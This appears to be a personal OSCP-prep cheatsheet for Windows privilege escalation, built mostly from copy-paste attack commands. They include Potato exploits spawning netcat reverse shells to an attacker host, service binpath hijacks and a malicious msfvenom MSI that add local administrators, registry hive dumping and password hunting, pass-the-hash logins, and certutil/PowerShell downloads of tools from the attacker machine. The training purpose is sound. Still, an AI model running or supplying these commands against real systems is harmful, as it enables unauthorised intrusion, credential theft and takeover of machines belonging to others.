---
tags: [oscp, privesc, windows, playbook, cheatsheet]
aliases: [Windows PrivEsc Playbook, Windows PrivEsc Cheatsheet]
---

# :LiTarget: Windows PrivEsc Playbook & Cheatsheet

Back to [[00 - Windows PrivEsc MOC]]

Decision flow + copy-paste commands. Deep dives linked throughout.

## :LiCompass: Decision tree

> [!abstract] Low-priv shell → SYSTEM
> 1. **`whoami /priv`** → special privilege? → [[03 - Token Privileges Overview]] (SeImpersonate → [[00 - Which Potato to Use]])
> 2. **AlwaysInstallElevated** both = 1? → malicious MSI → [[AlwaysInstallElevated]]
> 3. **Service misconfig** (perms / unquoted / writable binary)? → [[00 - Service Misconfigs Index]]
> 4. **Stored creds** (files / registry / cmdkey)? → reuse → [[04 - Windows Credential Hunting]]
> 5. **Scheduled task / startup** writable? → [[05 - Scheduled Tasks Startup and Kernel]]
> 6. **Unpatched kernel** (last resort) → [[05 - Scheduled Tasks Startup and Kernel]]
> 7. Any creds/hashes found → [[00 - Password Attacks MOC|Password Attacks]]

## :LiZap: First-contact enumeration (paste block)

```cmd
whoami /priv & whoami /groups

systeminfo

net user %username%

net localgroup administrators

reg query HKLM\Software\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated

reg query HKCU\Software\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated

cmdkey /list

schtasks /query /fo LIST /v | findstr /i "TaskName Run"

wmic service get name,pathname,startmode | findstr /i "auto" | findstr /i /v "c:\windows\\"
```

## :LiBot: Automated (triage with [[02 - Reading winPEAS and PrivescCheck]])
```cmd
winPEASx64.exe quiet servicesinfo

winPEASx64.exe quiet windowscreds

:: PowerShell
powershell -ep bypass

. .\PrivescCheck.ps1; Invoke-PrivescCheck

. .\PowerUp.ps1; Invoke-AllChecks
```

## :LiBomb: Potato (SeImpersonate / SeAssignPrimaryToken) → [[00 - Which Potato to Use]]
```cmd
PrintSpoofer64.exe -i -c cmd

GodPotato-NET4.exe -cmd "C:\Windows\Temp\nc.exe <KALI> 443 -e cmd.exe"

JuicyPotato.exe -l 1337 -p c:\windows\system32\cmd.exe -a "/c <cmd>" -t * -c "{CLSID}"

SharpEfsPotato.exe -p C:\Windows\Temp\nc.exe -a "<KALI> 443 -e cmd.exe"
```

## :LiSettings: Services → [[00 - Service Misconfigs Index]]
```cmd
accesschk.exe /accepteula -uwcqv %username% *

sc qc <service>

sc config <service> binpath= "cmd /c net localgroup administrators <user> /add"

sc stop <service> & sc start <service>

:: unquoted
wmic service get name,pathname,startmode | findstr /i /v "c:\windows\\" | findstr /i /v """
```

## :LiBomb: AlwaysInstallElevated → [[AlwaysInstallElevated]]
```bash
msfvenom -p windows/x64/exec CMD="net localgroup administrators <user> /add" -f msi -o evil.msi
```
```cmd
msiexec /quiet /qn /i C:\Windows\Temp\evil.msi
```

## :LiKey: Credentials → [[04 - Windows Credential Hunting]]
```cmd
findstr /si password *.txt *.ini *.config *.xml

reg query HKLM /f password /t REG_SZ /s

type C:\Windows\Panther\Unattend.xml

runas /savecred /user:admin "C:\Windows\Temp\nc.exe <KALI> 443 -e cmd.exe"

reg save hklm\sam C:\Windows\Temp\sam & reg save hklm\system C:\Windows\Temp\system
```

## :LiLockOpen: Reuse creds (after finding any)
```bash
evil-winrm -i <TARGET> -u <user> -p <pass>

:: pass-the-hash
evil-winrm -i <TARGET> -u <user> -H <NTLM>

xfreerdp /u:<user> /p:<pass> /v:<TARGET>

psexec.py <user>:<pass>@<TARGET>
```

## :LiBomb: Kernel (last resort)
```bash
:: on Kali, feed systeminfo output
wesng systeminfo.txt
```

## :LiPackage: File transfer (tools onto target)
```cmd
certutil -urlcache -f http://<KALI>/nc.exe C:\Windows\Temp\nc.exe

powershell iwr -uri http://<KALI>/winPEASx64.exe -outfile C:\Windows\Temp\wp.exe

:: SMB from kali: impacket-smbserver share . -smb2support
copy \\<KALI>\share\tool.exe C:\Windows\Temp\
```

## :LiTimer: Exam discipline
> [!warning] Don't skip steps, don't BSOD
> - Run `whoami /priv` and PrivescCheck/winPEAS **immediately** — most wins are one of the top categories.
> - Kernel exploits last — they risk crashing the box.
> - **Screenshot `whoami`/`hostname`** for proof before & after.
> - Note every change (binpath, replaced files) for cleanup + report.
> - Any password found → reuse everywhere (this host + others).

## :LiLink: Full notes
[[01 - Windows Enumeration Methodology]] · [[02 - Reading winPEAS and PrivescCheck]] · [[03 - Token Privileges Overview]] · [[00 - Which Potato to Use|Potato Attacks]] · [[00 - Service Misconfigs Index|Service Misconfigs]] · [[04 - Windows Credential Hunting]] · [[05 - Scheduled Tasks Startup and Kernel]]
